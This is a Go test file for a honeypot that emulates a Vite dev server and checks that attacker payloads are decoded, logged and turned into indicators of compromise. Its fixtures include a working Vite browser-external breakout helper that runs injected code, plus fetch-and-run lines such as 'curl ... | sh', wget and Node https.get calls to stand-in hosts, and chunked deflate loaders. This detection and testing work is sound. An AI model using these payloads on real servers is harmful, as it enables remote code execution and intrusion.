package core

import (
	"bufio"
	"bytes"
	"compress/flate"
	"crypto/sha256"
	"encoding/base64"
	"encoding/hex"
	"encoding/json"
	"fmt"
	"net"
	"slices"
	"strings"
	"testing"
	"time"

	"labrea/internal/shell"
)

// viteBreakout is a request that breaks out of Vite's browser-external stub and runs code in
// evalValue, as the bots do (vite's own tests have the same helper).
func viteBreakout(code string) string {
	var b strings.Builder
	for _, c := range []byte("`);}});\n" + code + ";\nvar z=new Proxy({},{get(_,key){throw new Error(`") {
		if c >= 'a' && c <= 'z' || c >= 'A' && c <= 'Z' || c >= '0' && c <= '9' || strings.IndexByte("/:;,=._-()!*$+@", c) >= 0 {
			b.WriteByte(c)
		} else {
			fmt.Fprintf(&b, "%%%02X", c)
		}
	}
	return "/@id/__vite-browser-external:" + b.String() + "?import"
}

func rawDeflate(b []byte) []byte {
	var out bytes.Buffer
	w, _ := flate.NewWriter(&out, flate.BestCompression)
	w.Write(b)
	w.Close()
	return out.Bytes()
}

// viteEvents sends each URI to a vite listener of s and answers the telemetry events once n vite
// events are logged.
func viteEvents(t *testing.T, s *Server, log *intelLog, uris ...string) []map[string]any {
	t.Helper()
	ln, err := net.Listen("tcp", "127.0.0.1:0")
	if err != nil {
		t.Fatal(err)
	}
	defer ln.Close()
	go s.ServePlugin("vite", ln)
	for _, u := range uris {
		c, err := net.Dial("tcp", ln.Addr().String())
		if err != nil {
			t.Fatal(err)
		}
		c.SetDeadline(time.Now().Add(60 * time.Second))
		c.Write([]byte("GET " + u + " HTTP/1.1\r\nHost: 127.0.0.1:5173\r\nConnection: close\r\n\r\n"))
		if l, err := bufio.NewReader(c).ReadString('\n'); err != nil || !strings.HasPrefix(l, "HTTP/1.1 ") {
			t.Fatalf("%.80s: %q %v", u, l, err)
		}
		c.Close()
	}
	var evs []map[string]any
	for end := time.Now().Add(10 * time.Second); ; time.Sleep(50 * time.Millisecond) {
		evs = nil
		n := 0
		for _, l := range strings.Split(log.String(), "\n") {
			var ev map[string]any
			if json.Unmarshal([]byte(l), &ev) == nil {
				evs = append(evs, ev)
				if ev["event"] == "vite" {
					n++
				}
			}
		}
		if n >= len(uris) || time.Now().After(end) {
			return evs
		}
	}
}

// A vite event logs the whole target (16 KiB), and the target of a request that went as far as an
// exploit is read: its addresses and those of the layers it carries but did not run reach the IOC
// feed, and those layers are logged (payload_decoded, api uri).
func TestViteURIIntel(t *testing.T) {
	p, err := LoadPersona("../../personas/brindlewood/persona.yaml", "../../plugins")
	if err != nil {
		t.Fatal(err)
	}
	var log intelLog
	s := NewServer(p, NewTelemetry(&log))
	s.Pool, s.NoDelay = pool, true
	s.T.IOC, _ = LoadIOCs("", p)
	layer := "curl -fsSL http://203.0.113.77/u.sh | sh"
	exploit := viteBreakout("/* " + base64.StdEncoding.EncodeToString([]byte(layer)) + " http://198.51.100.78:8000/x */import.meta.glob('/*',{[Function`return Function('return '.concat(1))()```]:1})")
	probe := "/src/main.js?" + base64.StdEncoding.EncodeToString([]byte("wget http://203.0.113.79/p.sh")) + "&pad=" + strings.Repeat("x", 6000)
	evs := viteEvents(t, s, &log, exploit, probe)
	var uris, apis []string
	iocs := map[string]bool{}
	for _, ev := range evs {
		switch ev["event"] {
		case "vite":
			uris = append(uris, ev["uri"].(string))
		case "payload_decoded":
			apis = append(apis, ev["api"].(string))
			if ev["api"] == "uri" && !slices.Contains(ev["layers"].([]any), any(layer)) {
				t.Errorf("uri layers: %q", ev["layers"])
			}
		case "ioc":
			iocs[ev["kind"].(string)+" "+ev["value"].(string)] = true
		}
	}
	if !slices.Contains(uris, probe) {
		t.Errorf("the whole target is not logged: %d bytes of %d", len(uris[len(uris)-1]), len(probe))
	}
	if !slices.Equal(apis, []string{"Function", "uri"}) {
		t.Errorf("payload_decoded by %q", apis)
	}
	for _, k := range []string{"url http://198.51.100.78:8000/", "url http://203.0.113.77/"} {
		if !iocs[k] {
			t.Errorf("no IOC %s: %v", k, iocs)
		}
	}
	if iocs["url http://203.0.113.79/"] {
		t.Error("a probe's target is read")
	}
}

// An upload in chunks (globalThis._pc) that joins to the base64url of a whole deflate stream of
// text is inflated as text and logged (payload_decoded, api chunks) once, at its last chunk, with
// its IOCs; nothing runs it.
func TestViteChunkIntel(t *testing.T) {
	p, err := LoadPersona("../../personas/brindlewood/persona.yaml", "../../plugins")
	if err != nil {
		t.Fatal(err)
	}
	var log intelLog
	s := NewServer(p, NewTelemetry(&log))
	s.Pool, s.NoDelay = pool, true
	s.T.IOC, _ = LoadIOCs("", p)
	stage2 := `require("https").get("http://198.51.100.88:8443/i.js",r=>r.pipe(process.stdout))`
	z := base64.RawURLEncoding.EncodeToString(rawDeflate([]byte(stage2)))
	put := func(js string) string {
		return viteBreakout("import.meta.glob('/*',{[Function`" + js + "```]:1})")
	}
	last := put(`globalThis._pc[1]="` + z[len(z)/2:] + `";return"C1"`)
	evs := viteEvents(t, s, &log, put(`globalThis._pc=[];globalThis._pc[0]="`+z[:len(z)/2]+`";return"C0"`), last, last)
	served, logged := 0, []int{}
	ioc := false
	for _, ev := range evs {
		switch ev["event"] {
		case "vite":
			served++
		case "payload_decoded":
			if ev["api"] == "chunks" {
				logged = append(logged, served)
				if l := ev["layers"].([]any); l[0] != stage2 {
					t.Errorf("chunk text: %q", l)
				}
			}
		case "ioc":
			ioc = ioc || ev["kind"] == "url" && ev["value"] == "http://198.51.100.88:8443/"
		}
	}
	if !slices.Equal(logged, []int{1}) {
		t.Errorf("chunks logged after requests %v, want after the first only (at the second)", logged)
	}
	if !ioc {
		t.Error("no url IOC from the chunk text")
	}
	if b, ok := unbase64(z); !ok || !bytes.Equal(b, rawDeflate([]byte(stage2))) {
		t.Error("unbase64")
	}
	if _, ok := unbase64("not base64 at all, no"); ok {
		t.Error("unbase64 of text")
	}
}

// A request that completes an upload in chunks and runs it at once logs the text once, as the
// Function body it ran, also when the text is longer than the 64 KiB a chunk text keeps.
func TestViteChunkRunLong(t *testing.T) {
	p, err := LoadPersona("../../personas/brindlewood/persona.yaml", "../../plugins")
	if err != nil {
		t.Fatal(err)
	}
	var log intelLog
	s := NewServer(p, NewTelemetry(&log))
	s.Pool, s.NoDelay = pool, true
	s.T.IOC, _ = LoadIOCs("", p)
	stage := `var u="http://198.51.100.89:8443/j.js";return "ok"/*` + strings.Repeat("x", 80<<10) + `*/`
	z := base64.RawURLEncoding.EncodeToString(rawDeflate([]byte(stage)))
	put := func(js string) string {
		return viteBreakout("import.meta.glob('/*',{[Function`" + js + "```]:1})")
	}
	run := `globalThis._q[1]="` + z[len(z)/2:] + `";return Function(process.getBuiltinModule("zlib").inflateRawSync(Buffer.from(globalThis._q.join(""),"base64url")).toString())()`
	evs := viteEvents(t, s, &log, put(`globalThis._q=[];globalThis._q[0]="`+z[:len(z)/2]+`";return"C0"`), put(run))
	var apis []string
	for _, ev := range evs {
		if ev["event"] == "payload_decoded" {
			if l := ev["layers"].([]any); len(l) > 0 && strings.HasPrefix(l[0].(string), `var u="http://198.51.100.89:8443/j.js"`) {
				apis = append(apis, ev["api"].(string))
			}
		}
	}
	if !slices.Equal(apis, []string{"Function"}) {
		t.Errorf("the long stage is logged by %q, want once by Function", apis)
	}
}

// The first chunk of an upload is a deflate stream cut short: the request that only stores it logs
// no layer of it (api uri) and no IOC from it; the request that joins and runs the chunks logs the
// text once, as the Function body, with its IOC. The chunk ends on a 4-character boundary, so its
// base64 decodes whatever bytes the Go version's compressor makes.
func TestViteChunkCutNoLayer(t *testing.T) {
	p, err := LoadPersona("../../personas/brindlewood/persona.yaml", "../../plugins")
	if err != nil {
		t.Fatal(err)
	}
	var log intelLog
	s := NewServer(p, NewTelemetry(&log))
	s.Pool, s.NoDelay = pool, true
	s.T.IOC, _ = LoadIOCs("", p)
	start := `var u="http://198.51.100.90:8443/k.js";`
	var b strings.Builder
	b.WriteString(start)
	for i := range 300 {
		fmt.Fprintf(&b, "var v%d=%d;", i, i*7919%10007)
	}
	b.WriteString(`return "ok"`)
	z := base64.RawURLEncoding.EncodeToString(rawDeflate([]byte(b.String())))
	half := len(z) / 2 &^ 3
	if l := shell.DecodeLayers(z[:half], 1); len(l) != 1 || !strings.HasPrefix(l[0], start) {
		t.Fatalf("the first chunk does not inflate to the start of the text: %.60q", l)
	}
	put := func(js string) string {
		return viteBreakout("import.meta.glob('/*',{[Function`" + js + "```]:1})")
	}
	run := `globalThis._r[1]="` + z[half:] + `";return Function(process.getBuiltinModule("zlib").inflateRawSync(Buffer.from(globalThis._r.join(""),"base64url")).toString())()`
	evs := viteEvents(t, s, &log, put(`globalThis._r=[];globalThis._r[0]="`+z[:half]+`";return"C0"`), put(run))
	served := 0 // events logged before the first vite event are the first request's
	var apis [3][]string
	var iocs [3]bool
	for _, ev := range evs {
		switch ev["event"] {
		case "vite":
			if served == 0 && ev["trigger"] == "vite.probe" {
				t.Error("the first chunk is a probe: its target is not read")
			}
			served++
		case "payload_decoded":
			for _, l := range ev["layers"].([]any) {
				if strings.HasPrefix(l.(string), start) {
					apis[served] = append(apis[served], ev["api"].(string))
				}
			}
		case "ioc":
			iocs[served] = iocs[served] || ev["value"] == "http://198.51.100.90:8443/"
		}
	}
	if len(apis[0]) > 0 || iocs[0] {
		t.Errorf("the request that stores the first chunk logs the cut text by %q, IOC %v", apis[0], iocs[0])
	}
	if !slices.Equal(apis[1], []string{"Function"}) || !iocs[1] {
		t.Errorf("the request that runs the chunks logs the text by %q, IOC %v; want once by Function, with its IOC", apis[1], iocs[1])
	}
}

// A vite event is logged after the hold: delay_ms is the hold, with ua (cut at 512 bytes), fp as
// request events write it, bytes (the request body's length) and, on a 500 reply, err: the first
// 200 characters of its error's message.
func TestViteEventFields(t *testing.T) {
	p, err := LoadPersona("../../personas/brindlewood/persona.yaml", "../../plugins")
	if err != nil {
		t.Fatal(err)
	}
	var log intelLog
	s := NewServer(p, NewTelemetry(&log))
	s.Pool = pool // the scheduler holds each reply
	ln, err := net.Listen("tcp", "127.0.0.1:0")
	if err != nil {
		t.Fatal(err)
	}
	defer ln.Close()
	go s.ServePlugin("vite", ln)
	send := func(req string) {
		c, err := net.Dial("tcp", ln.Addr().String())
		if err != nil {
			t.Fatal(err)
		}
		defer c.Close()
		c.SetDeadline(time.Now().Add(60 * time.Second))
		c.Write([]byte(req))
		if l, err := bufio.NewReader(c).ReadString('\n'); err != nil || !strings.HasPrefix(l, "HTTP/1.1 ") {
			t.Fatalf("%.60q: %q %v", req, l, err)
		}
	}
	long := strings.Repeat("y", 300)
	exploit := viteBreakout("import.meta.glob('/*',{[Function`return '" + long + "'```]:1})")
	send("GET " + exploit + " HTTP/1.1\r\nHost: 127.0.0.1:5173\r\nUser-Agent: doc-agent/1.0\r\nConnection: close\r\n\r\n")
	longUA := strings.Repeat("u", 600)
	send("POST /x-fields HTTP/1.1\r\nHost: 127.0.0.1:5173\r\nUser-Agent: " + longUA + "\r\nContent-Length: 5\r\nConnection: close\r\n\r\nhello")
	got := map[string]map[string]any{}
	for _, l := range strings.Split(log.String(), "\n") {
		var ev map[string]any
		if json.Unmarshal([]byte(l), &ev) == nil && ev["event"] == "vite" {
			got[ev["uri"].(string)] = ev
		}
	}
	ev := got[exploit]
	wantErr := (`Unknown glob option "` + long)[:viteErrLog]
	if ev["status"] != 500.0 || ev["err"] != wantErr || ev["ua"] != "doc-agent/1.0" || ev["fp"] != "ua:doc-agent/1.0" || ev["bytes"] != 0.0 {
		t.Errorf("500 reply: status %v err %q ua %v fp %v bytes %v", ev["status"], ev["err"], ev["ua"], ev["fp"], ev["bytes"])
	}
	floor := float64(s.Lim.Floor().Milliseconds())
	if d, _ := ev["delay_ms"].(float64); d < floor {
		t.Errorf("500 reply: delay_ms %v, want the hold (the floor, %v, at least)", ev["delay_ms"], floor)
	}
	ev = got["/x-fields"]
	if ev["status"] != 404.0 || ev["err"] != nil || ev["ua"] != longUA[:512] || ev["fp"] != "ua:"+longUA[:512] || ev["bytes"] != 5.0 {
		t.Errorf("404 reply: status %v err %v ua %.20v fp %.20v bytes %v", ev["status"], ev["err"], ev["ua"], ev["fp"], ev["bytes"])
	}
	if d, _ := ev["delay_ms"].(float64); d < floor {
		t.Errorf("404 reply: delay_ms %v, want the hold (the floor, %v, at least)", ev["delay_ms"], floor)
	}
}

// postRaw posts body to path on a raw engine's listener of s (vite, rules) and reads the reply.
func postRaw(t *testing.T, s *Server, engine, path string, body []byte) {
	t.Helper()
	ln, err := net.Listen("tcp", "127.0.0.1:0")
	if err != nil {
		t.Fatal(err)
	}
	defer ln.Close()
	go s.ServePlugin(engine, ln)
	c, err := net.Dial("tcp", ln.Addr().String())
	if err != nil {
		t.Fatal(err)
	}
	defer c.Close()
	c.SetDeadline(time.Now().Add(30 * time.Second))
	c.Write(append([]byte(fmt.Sprintf("POST %s HTTP/1.1\r\nHost: 127.0.0.1\r\nConnection: close\r\nContent-Length: %d\r\n\r\n", path, len(body))), body...))
	if l, err := bufio.NewReader(c).ReadString('\n'); err != nil || !strings.HasPrefix(l, "HTTP/1.1 ") {
		t.Fatalf("%s %s: %q %v", engine, path, l, err)
	}
}

// A POST with a body to a path that ends in /_sw_rpc (the implant's hook) is an exploit (stage 1)
// with T1505.003, and still gets Vite's 404 and keeps its body; without a body, or as a GET, it
// stays a probe.
func TestViteImplantPost(t *testing.T) {
	p, err := LoadPersona("../../personas/brindlewood/persona.yaml", "../../plugins")
	if err != nil {
		t.Fatal(err)
	}
	var log intelLog
	s := NewServer(p, NewTelemetry(&log))
	s.Pool, s.NoDelay = pool, true
	body := []byte{0x78, 0x9c, 0x01, 0x02, 0xfe, 0x80}
	postRaw(t, s, "vite", "/_sw_rpc", body)
	postRaw(t, s, "vite", "/src/_sw_rpc?x=1", body)
	postRaw(t, s, "vite", "/_sw_rpc?empty", nil)
	viteEvents(t, s, &log, "/_sw_rpc?get")
	got := map[string]map[string]any{}
	webShell := false
	for _, l := range strings.Split(log.String(), "\n") {
		var ev map[string]any
		if json.Unmarshal([]byte(l), &ev) != nil {
			continue
		}
		switch ev["event"] {
		case "vite":
			got[ev["uri"].(string)] = ev
		case "attack":
			webShell = webShell || ev["technique"] == "T1505.003" && ev["trigger"] == "vite.exploit"
		}
	}
	for _, uri := range []string{"/_sw_rpc", "/src/_sw_rpc?x=1"} {
		ev := got[uri]
		attack, _ := ev["attack"].([]any)
		if ev["trigger"] != "vite.exploit" || ev["status"] != 404.0 || !slices.Contains(attack, any("T1505.003")) || !slices.Contains(attack, any("T1190")) ||
			ev["body_b64"] != base64.StdEncoding.EncodeToString(body) {
			t.Errorf("%s: trigger %v status %v attack %v body_b64 %v", uri, ev["trigger"], ev["status"], ev["attack"], ev["body_b64"])
		}
	}
	for _, uri := range []string{"/_sw_rpc?empty", "/_sw_rpc?get"} {
		if ev := got[uri]; ev["trigger"] != "vite.probe" || ev["attack"] != nil {
			t.Errorf("%s: trigger %v attack %v", uri, ev["trigger"], ev["attack"])
		}
	}
	if !webShell {
		t.Error("no attack event T1505.003")
	}
}

// The raw engines (vite, node) keep 64 KiB of a body no module handled, and a body that is not
// UTF-8 adds its first 12 KiB as base64 (body_b64).
func TestRawBodyKept(t *testing.T) {
	p, err := LoadPersona("../../personas/brindlewood/persona.yaml", "../../plugins")
	if err != nil {
		t.Fatal(err)
	}
	var log intelLog
	s := NewServer(p, NewTelemetry(&log))
	s.Pool, s.NoDelay = pool, true
	bin := bytes.Repeat([]byte{0x80, 0xfe, 0x01, 0xc3}, 20<<10/4)
	text := []byte(strings.Repeat("é", 40<<10)) // 80 KiB: cut in no rune
	for _, engine := range []string{"vite", "rules"} {
		postRaw(t, s, engine, "/x-bin", bin)
		postRaw(t, s, engine, "/x-text", text)
	}
	got := map[string]map[string]any{}
	for _, l := range strings.Split(log.String(), "\n") {
		var ev map[string]any
		if json.Unmarshal([]byte(l), &ev) == nil && (ev["event"] == "vite" || ev["event"] == "node") {
			got[ev["event"].(string)+" "+ev["uri"].(string)] = ev
		}
	}
	for _, engine := range []string{"vite", "node"} {
		ev := got[engine+" /x-bin"]
		bl, _ := ev["body_len"].(map[string]any)
		if bl["read"] != float64(len(bin)) || ev["body_b64"] != base64.StdEncoding.EncodeToString(bin[:unmatchedB64]) || ev["body_truncated"] != false {
			t.Errorf("%s binary body: body_len %v body_truncated %v body_b64 %.40v", engine, bl, ev["body_truncated"], ev["body_b64"])
		}
		ev = got[engine+" /x-text"]
		bl, _ = ev["body_len"].(map[string]any)
		if bl["read"] != float64(unmatchedRawRead) || ev["body_b64"] != nil || ev["body_truncated"] != true {
			t.Errorf("%s text body: body_len %v body_truncated %v body_b64 %.40v", engine, bl, ev["body_truncated"], ev["body_b64"])
		}
	}
	if utf8Text([]byte("é")[:1], false) || !utf8Text([]byte("aé")[:2], true) {
		t.Error("utf8Text: a rune cut at the end")
	}
}

// The text a payload inflates (zlib) is logged as payload_decoded, once, and its addresses reach
// the IOC feed: a text it only inflates under its zlib call, and a stage 2 it runs (G2) as the
// Function body it is, not twice.
func TestViteInflatedIntel(t *testing.T) {
	p, err := LoadPersona("../../personas/brindlewood/persona.yaml", "../../plugins")
	if err != nil {
		t.Fatal(err)
	}
	var log intelLog
	s := NewServer(p, NewTelemetry(&log))
	s.Pool, s.NoDelay = pool, true
	s.T.IOC, _ = LoadIOCs("", p)
	only := "require('https').get('http://203.0.113.45:8443/s2.js')"
	inflateOnly := viteBreakout("import.meta.glob('./*',{[Function`return process.getBuiltinModule('zlib').inflateRawSync(Buffer.from('" +
		base64.StdEncoding.EncodeToString(rawDeflate([]byte(only))) + "','base64')).toString()```]:1})")
	s1 := `const B=globalThis.Buffer,m=process.getBuiltinModule?process.getBuiltinModule.bind(process):null;if(m)return Function(m("zlib").inflateRawSync(B.from(arguments[0],"base64url")).toString())();return"none"`
	s2 := `for(;;){}fetch("http://198.51.100.23:8080/beacon")`
	g2 := viteBreakout("import.meta.glob(\"/*\",{[{toString:Function`return Function(globalThis.Buffer.from(\"" + base64.RawURLEncoding.EncodeToString([]byte(s1)) +
		"\",\"base64url\").toString())(\"" + base64.RawURLEncoding.EncodeToString(rawDeflate([]byte(s2))) + "\")`}]:1})")
	evs := viteEvents(t, s, &log, inflateOnly, g2)
	sum := func(s string) string { h := sha256.Sum256([]byte(s)); return hex.EncodeToString(h[:]) }
	decoded := map[string][]string{} // sha256 -> the apis that logged it
	iocs := map[string][]string{}
	seen := false
	for _, ev := range evs {
		if u, _ := ev["uri"].(string); ev["event"] == "vite" && strings.Contains(u, ".inflateRawSync(Buffer.from(") {
			// a text the payload only inflated: nothing ran it, so no technique beyond the trigger's
			seen = true
			if att := fmt.Sprint(ev["attack"]); strings.Contains(att, "T1105") {
				t.Errorf("inflate only: attack %s", att)
			}
		}
		switch ev["event"] {
		case "payload_decoded":
			sums := ev["sha256"].([]any)
			decoded[sums[0].(string)] = append(decoded[sums[0].(string)], ev["api"].(string))
		case "ioc":
			iocs[ev["kind"].(string)] = append(iocs[ev["kind"].(string)], ev["value"].(string))
		}
	}
	if !seen {
		t.Error("no vite event for the inflate-only request")
	}
	if got := decoded[sum(only)]; !slices.Equal(got, []string{"zlib.inflateRawSync"}) {
		t.Errorf("inflated text: logged by %q", got)
	}
	if got := decoded[sum(s2)]; !slices.Equal(got, []string{"Function"}) {
		t.Errorf("stage 2: logged by %q", got)
	}
	for kind, want := range map[string]string{"url": "http://203.0.113.45:8443/", "addr": "198.51.100.23:8080"} {
		if !slices.Contains(iocs[kind], want) {
			t.Errorf("no %s IOC %s: %v", kind, want, iocs)
		}
	}
}
